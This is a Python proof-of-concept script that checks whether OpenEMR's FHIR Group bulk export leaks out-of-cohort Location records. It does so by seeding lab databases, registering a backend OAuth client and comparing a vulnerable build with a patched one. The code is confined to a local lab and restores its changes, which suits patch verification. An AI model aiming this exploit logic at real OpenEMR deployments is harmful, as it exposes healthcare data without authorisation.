#!/usr/bin/env python3
"""CVE-2026-25135 FHIR Group bulk-export out-of-cohort Location leak differential.

Group/$export must only return resources in the group's patient compartment. On vuln 7.0.4.0
FhirLocationService has NO export() override -> inherits the default trait export() that dumps
ALL Location/facility resources ignoring the Group cohort. The 8.0.0.0 patch adds
FhirLocationService::export() that, for a GROUP export, filters by the group's patient uuids
(and returns nothing if the cohort is empty of locations).

Fixture (admin config, snapshot/restore): provider 'clinician' given an NPI + a uuid_mapping
Group row (=> a FHIR Group with its paneled patients); patient 1001 paneled to that provider;
a distinctively-named out-of-cohort facility 'AMNDR-OUT-25135'. We run Group/$export as a
backend-services system client and read the Location NDJSON off disk.
If the out-of-cohort facility appears on vuln but not patched -> leak confirmed.

Revision notes (this revision has NOT been executed against the lab):
  - The previous revision stopped in the fixture SQL on both builds: @cuuid was NULL. That
    means 'clinician' is either missing or has no users.uuid yet. The database was not
    inspected to tell which. A missing user or patient is now reported by name, and an
    existing row with a NULL uuid is given one (both tables are snapshot/restored).
  - src/oauth_backend.py needs the third-party 'cryptography' and 'jwt' packages, and
    'cryptography' is missing from the interpreter that runs this PoC. The same
    client_credentials flow (RS384 private_key_jwt) is done here with the standard
    library plus requests, so oauth_backend is not imported. The RSA code is for
    throwaway lab keys only.
  - Accepts the AMENDER runner's flags and returns a real exit code:
    0 = confirmed, 2 = not confirmed, 3 = lab/environment problem.
  - Ports and containers come from logs/lab_targets.json (7.0.4.0 = 8087, 8.0.0.0 = 8089).
  - App and DB are separate containers: SQL runs in the DB one, export files are read from
    the app one.
  - A failed or incomplete patched run does not count as "filtered on patched".
  - Not restored afterwards: the rest_system_scopes_api global and the registered OAuth client.
  - Open issue: data/cve_2026_25135.json records that Location bulk export wrote 0 records
    in the earlier lab, even at system level. If that still holds, this exits 2.
"""
import argparse, base64, hashlib, math, os, secrets, sys, time, uuid as U, subprocess, json, shlex
from urllib.parse import urlparse
ROOT = "/home/rezwan/amender-v2"
sys.path.insert(0, os.path.join(ROOT, "src"))
import db_snapshot as snap
import requests
requests.packages.urllib3.disable_warnings()

OUT_FACILITY = "AMNDR-OUT-25135"
SCOPE = ("system/Group.$export system/Patient.$export system/Location.read "
         "system/Patient.read system/Group.read system/*.$bulkdata-status")
TABLES = ["users", "uuid_mapping", "patient_data", "facility", "documents", "categories_to_documents"]
VULN_VERSION = "7.0.4.0"
PATCHED_VERSION = "8.0.0.0"
RSA_E = 65537
# ASN.1 DigestInfo prefix for SHA-384 (RFC 8017, section 9.2)
SHA384_PREFIX = bytes.fromhex("3041300d060960864801650304020205000430")

class FixtureError(RuntimeError):
    """The lab build lacks a user or patient this PoC depends on."""

def load_lab():
    with open(os.path.join(ROOT, "logs", "lab_targets.json")) as fh:
        return {int(e["port"]): e for e in json.load(fh)}

def port_for(lab, version):
    return next((p for p, e in lab.items() if e["version"] == version), None)

def cexec(c, cmd, inp=None):
    return subprocess.run(["docker", "exec", "-i", c, "sh", "-lc", cmd],
                          input=inp, capture_output=True, text=True, timeout=60)

def mysql(c, sql):
    r = cexec(c, "mysql -uroot -proot openemr -N", inp=sql)
    if r.returncode != 0:
        raise RuntimeError(f"mysql failed in {c}: {r.stderr.strip()[:300]}")
    return r.stdout.strip()

def b64u(b):
    return base64.urlsafe_b64encode(b).decode().rstrip("=")

def b64u_int(n):
    return b64u(n.to_bytes((n.bit_length() + 7) // 8, "big"))

def is_probable_prime(n, rounds=40):
    if n < 2:
        return False
    for sp in (2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71):
        if n % sp == 0:
            return n == sp
    d, s = n - 1, 0
    while d % 2 == 0:
        d //= 2
        s += 1
    for _ in range(rounds):
        x = pow(secrets.randbelow(n - 3) + 2, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(s - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True

def gen_prime(bits):
    while True:
        # Top two bits set so the product of two primes has the full key length.
        n = secrets.randbits(bits) | (3 << (bits - 2)) | 1
        if n % RSA_E != 1 and is_probable_prime(n):
            return n

def gen_rsa_key(bits=2048):
    p = gen_prime(bits // 2)
    q = gen_prime(bits // 2)
    while q == p:
        q = gen_prime(bits // 2)
    lam = (p - 1) * (q - 1) // math.gcd(p - 1, q - 1)
    return p * q, pow(RSA_E, -1, lam)

def sign_rs384(claims, kid, n, d):
    header = {"typ": "JWT", "alg": "RS384", "kid": kid}
    signing_input = ".".join(b64u(json.dumps(part, separators=(",", ":")).encode())
                             for part in (header, claims))
    k = (n.bit_length() + 7) // 8
    t = SHA384_PREFIX + hashlib.sha384(signing_input.encode()).digest()
    em = b"\x00\x01" + b"\xff" * (k - len(t) - 3) + b"\x00" + t
    sig = pow(int.from_bytes(em, "big"), d, n).to_bytes(k, "big")
    return signing_input + "." + b64u(sig)

def enable_system_scopes(c):
    mysql(c, "UPDATE globals SET gl_value='1' WHERE gl_name='rest_system_scopes_api';")

def get_system_bearer(base, c, scope):
    n, d = gen_rsa_key()
    kid = U.uuid4().hex
    jwk = {"kty": "RSA", "n": b64u_int(n), "e": b64u_int(RSA_E),
           "alg": "RS384", "use": "sig", "kid": kid}
    reg = {"application_type": "private",
           "redirect_uris": ["http://localhost/callback"],
           "post_logout_redirect_uris": ["http://localhost/callback"],
           "client_name": "AMNDR-backend",
           "token_endpoint_auth_method": "private_key_jwt",
           "contacts": ["amndr@example.com"],
           "grant_types": ["client_credentials"],
           "jwks": {"keys": [jwk]},
           "scope": scope}
    r = requests.post(base + "/oauth2/default/registration", json=reg, verify=False, timeout=30)
    if r.status_code not in (200, 201):
        return {"ok": False, "stage": "register", "http": r.status_code, "detail": r.text[:400]}
    cid = r.json()["client_id"]
    mysql(c, f"UPDATE oauth_clients SET is_enabled=1 WHERE client_id='{cid}';")

    token_url = base + "/oauth2/default/token"
    now = int(time.time())
    claims = {"iss": cid, "sub": cid, "aud": token_url, "jti": U.uuid4().hex,
              "iat": now, "exp": now + 300}
    data = {"grant_type": "client_credentials", "scope": scope,
            "client_assertion_type": "urn:ietf:params:oauth:client-assertion-type:jwt-bearer",
            "client_assertion": sign_rs384(claims, kid, n, d)}
    t = requests.post(token_url, data=data, verify=False, timeout=30)
    try:
        td = t.json()
    except ValueError:
        td = {}
    if "access_token" not in td:
        return {"ok": False, "stage": "token", "http": t.status_code,
                "detail": t.text[:500], "client_id": cid}
    return {"ok": True, "access_token": td["access_token"], "scope": td.get("scope"), "client_id": cid}

def ensure_fixture_uuids(c):
    """Check the clinician and patient 1001 exist, and fill in a uuid where it is NULL.

    Rows inserted by raw SQL have no uuid until OpenEMR's own services assign one.
    """
    for table, where in (("users", "username='clinician'"), ("patient_data", "pid=1001")):
        if int(mysql(c, f"SELECT COUNT(*) FROM {table} WHERE {where};") or 0) == 0:
            raise FixtureError(f"no {table} row with {where} in {c}; "
                               "run the stage0 provisioning for this build first")
        mysql(c, f"UPDATE {table} SET uuid=UNHEX('{U.uuid4().hex}') "
                 f"WHERE {where} AND uuid IS NULL LIMIT 1;")

def run(port, app):
    # Must be 'localhost': the token audience has to match site_addr_oath.
    base = f"http://localhost:{port}"
    c = snap.DB_CONTAINER[port]
    guid = str(U.uuid4()); ghex = guid.replace("-", "")
    ensure_fixture_uuids(c)
    mysql(c, f"""SET @cid=(SELECT id FROM users WHERE username='clinician' AND uuid IS NOT NULL ORDER BY id LIMIT 1);
SET @cuuid=(SELECT uuid FROM users WHERE id=@cid);
UPDATE users SET npi='1234567893' WHERE id=@cid;
UPDATE patient_data SET providerID=@cid WHERE pid=1001;
DELETE FROM facility WHERE name='{OUT_FACILITY}';
INSERT INTO facility (name,service_location,billing_location,uuid) VALUES ('{OUT_FACILITY}',1,0,UNHEX(REPLACE(UUID(),'-','')));
UPDATE facility SET last_updated=NOW();
DELETE FROM uuid_mapping WHERE resource='Group' AND target_uuid=@cuuid;
INSERT INTO uuid_mapping (uuid,resource,`table`,target_uuid,created) VALUES (UNHEX('{ghex}'),'Group','users',@cuuid,NOW());""")
    total_facilities = int(mysql(c, "SELECT COUNT(*) FROM facility;") or 0)
    enable_system_scopes(c)
    tok = get_system_bearer(base, c, SCOPE)
    if not tok.get("ok"):
        return {"token_error": tok}
    at = tok["access_token"]
    h = {"Authorization": f"Bearer {at}", "Accept": "application/fhir+json", "Prefer": "respond-async"}
    r = requests.get(f"{base}/apis/default/fhir/Group/{guid}/$export?_type=Location",
                     headers=h, timeout=90, verify=False, allow_redirects=False)
    out = {"kickoff": r.status_code, "status": None, "total_facilities": total_facilities,
           "group_uuid": guid, "completed": False}
    su = r.headers.get("Content-Location")
    if not su:
        out["detail"] = f"no Content-Location in kickoff response: {r.text[:300]}"
        return out
    man = None
    for _ in range(15):
        sr = requests.get(su, headers={"Authorization": f"Bearer {at}"}, timeout=60, verify=False)
        out["status"] = sr.status_code
        if sr.status_code == 200:
            man = sr.json(); break
        time.sleep(1)
    if man is None:
        out["detail"] = f"export did not complete: {sr.text[:300]}"
        return out
    outputs = man.get("output") or []
    types = {o["url"].split("/")[-1]: o["type"] for o in outputs}
    ids = [i for i in types if i.isdigit()]
    if len(ids) != len(types):
        out["detail"] = f"unexpected output urls in manifest: {json.dumps(outputs)[:300]}"
        return out
    docs = mysql(c, "SELECT id,url FROM documents WHERE id IN (" + ",".join(ids) + ");") if ids else ""
    loc_names, created_files, unread = [], [], []
    loc_count = 0
    seen = set()
    for line in docs.splitlines():
        f = line.split("\t")
        if len(f) < 2:
            continue
        did, url = f[0], f[1]
        seen.add(did)
        path = url.replace("file://", "")
        created_files.append(path)
        rd = cexec(app, f"cat {shlex.quote(path)}")
        if rd.returncode != 0:
            unread.append(path)
            continue
        if types.get(did) == "Location":
            for ln in rd.stdout.splitlines():
                ln = ln.strip()
                if not ln:
                    continue
                try:
                    res = json.loads(ln)
                except ValueError:
                    continue
                loc_count += 1
                loc_names.append(res.get("name"))
    out["export_files"] = created_files
    missing = sorted(set(ids) - seen)
    if unread or missing:
        out["detail"] = f"export output not readable: files={unread} missing document ids={missing}"
        return out
    out.update({"completed": True, "location_count": loc_count, "location_names": loc_names,
                "out_of_cohort_leaked": OUT_FACILITY in loc_names})
    return out

def parse_args():
    ap = argparse.ArgumentParser(description="CVE-2026-25135 Group export differential (local lab only)")
    ap.add_argument("-t", "--target", default="", help="Base URL of the vulnerable lab build")
    ap.add_argument("-u", "--user", default="admin", help="Accepted for the runner; unused")
    ap.add_argument("-P", "--password", default="", help="Accepted for the runner; unused")
    ap.add_argument("-f", "--probe-file", default="", help="Accepted for the runner; unused")
    ap.add_argument("--site", default="default", help="Accepted for the runner; unused")
    return ap.parse_args()

def main():
    args = parse_args()
    try:
        lab = load_lab()
    except (OSError, ValueError, KeyError) as e:
        print(f"Cannot load lab_targets.json: {e}")
        return 3
    vuln, patched = port_for(lab, VULN_VERSION), port_for(lab, PATCHED_VERSION)
    if args.target:
        t = urlparse(args.target)
        if t.hostname not in ("localhost", "127.0.0.1"):
            print("Refusing: this PoC only runs against the local lab.")
            return 3
        if t.port in lab:
            vuln = t.port
        else:
            print(f"NOTE: {args.target} is not a registered lab build; "
                  f"using the registered {VULN_VERSION} build on port {vuln} instead.")
    if vuln is None or patched is None:
        print(f"Lab builds {VULN_VERSION} and {PATCHED_VERSION} must both be registered.")
        return 3
    if lab[vuln]["version"] != VULN_VERSION:
        print(f"Target port {vuln} runs {lab[vuln]['version']}, but this differential needs {VULN_VERSION}.")
        return 3

    results = {}
    fixture_missing = False
    for port, label in ((vuln, "VULN"), (patched, "PATCHED")):
        entry = lab[port]
        app = entry["app_container"]
        print(f"\n===== [{label} {entry['version']} :{port}] =====")
        try:
            snap.snapshot(port, TABLES)
        except Exception as e:
            print(f"  snapshot failed, nothing was modified: {e}")
            return 3
        try:
            r = run(port, app); results[port] = r
            if "token_error" in r:
                print("  TOKEN ERROR:", json.dumps(r["token_error"])[:400]); continue
            print(f"  total facilities in system: {r.get('total_facilities')}")
            print(f"  export kickoff/status: {r.get('kickoff')}/{r.get('status')}")
            if r.get("detail"):
                print(f"  detail: {r['detail']}")
            print(f"  Location resources returned: {r.get('location_count')} -> names={r.get('location_names')}")
            print(f"  OUT-OF-COHORT facility '{OUT_FACILITY}' in export: {r.get('out_of_cohort_leaked')}")
        except FixtureError as e:
            fixture_missing = True
            print(f"  FIXTURE MISSING: {e}")
        except Exception:
            import traceback; traceback.print_exc()
        finally:
            # restore DB first, then delete on-disk export files we created
            snap.restore(port, TABLES)
            for p in results.get(port, {}).get("export_files", []):
                cexec(app, f"rm -f {shlex.quote(p)}")
            # remove empty export job dirs we created
            export_dir = entry["webroot"] + "/sites/default/documents/system-fhir-export"
            cexec(app, f"find {shlex.quote(export_dir)} -type d -empty -delete 2>/dev/null")
            resid = snap.row_count(port, "facility", f"name='{OUT_FACILITY}'")
            print(f"  restored; residual out-facility rows={resid}")

    print("\n===== DIFFERENTIAL =====")
    v = results.get(vuln, {}); p = results.get(patched, {})
    print(f"  VULN {vuln}: {v.get('location_count')} locations, out-of-cohort leaked={v.get('out_of_cohort_leaked')}")
    print(f"  PATCHED {patched}: {p.get('location_count')} locations, out-of-cohort leaked={p.get('out_of_cohort_leaked')}")
    if fixture_missing:
        print("  => LAB PROBLEM: a required user or patient is missing, so the test could not run.")
        return 3
    if not (v.get("completed") and p.get("completed")):
        print("  => INCONCLUSIVE: the export did not complete on both builds.")
        return 2
    if v["out_of_cohort_leaked"] and not p["out_of_cohort_leaked"]:
        print("  [+] CONFIRMED: Group bulk-export leaks out-of-cohort Location data on vuln, filtered on patched.")
        return 0
    print("  => NOT DEMONSTRATED: no leak differential between the two builds.")
    return 2

if __name__ == "__main__":
    sys.exit(main())
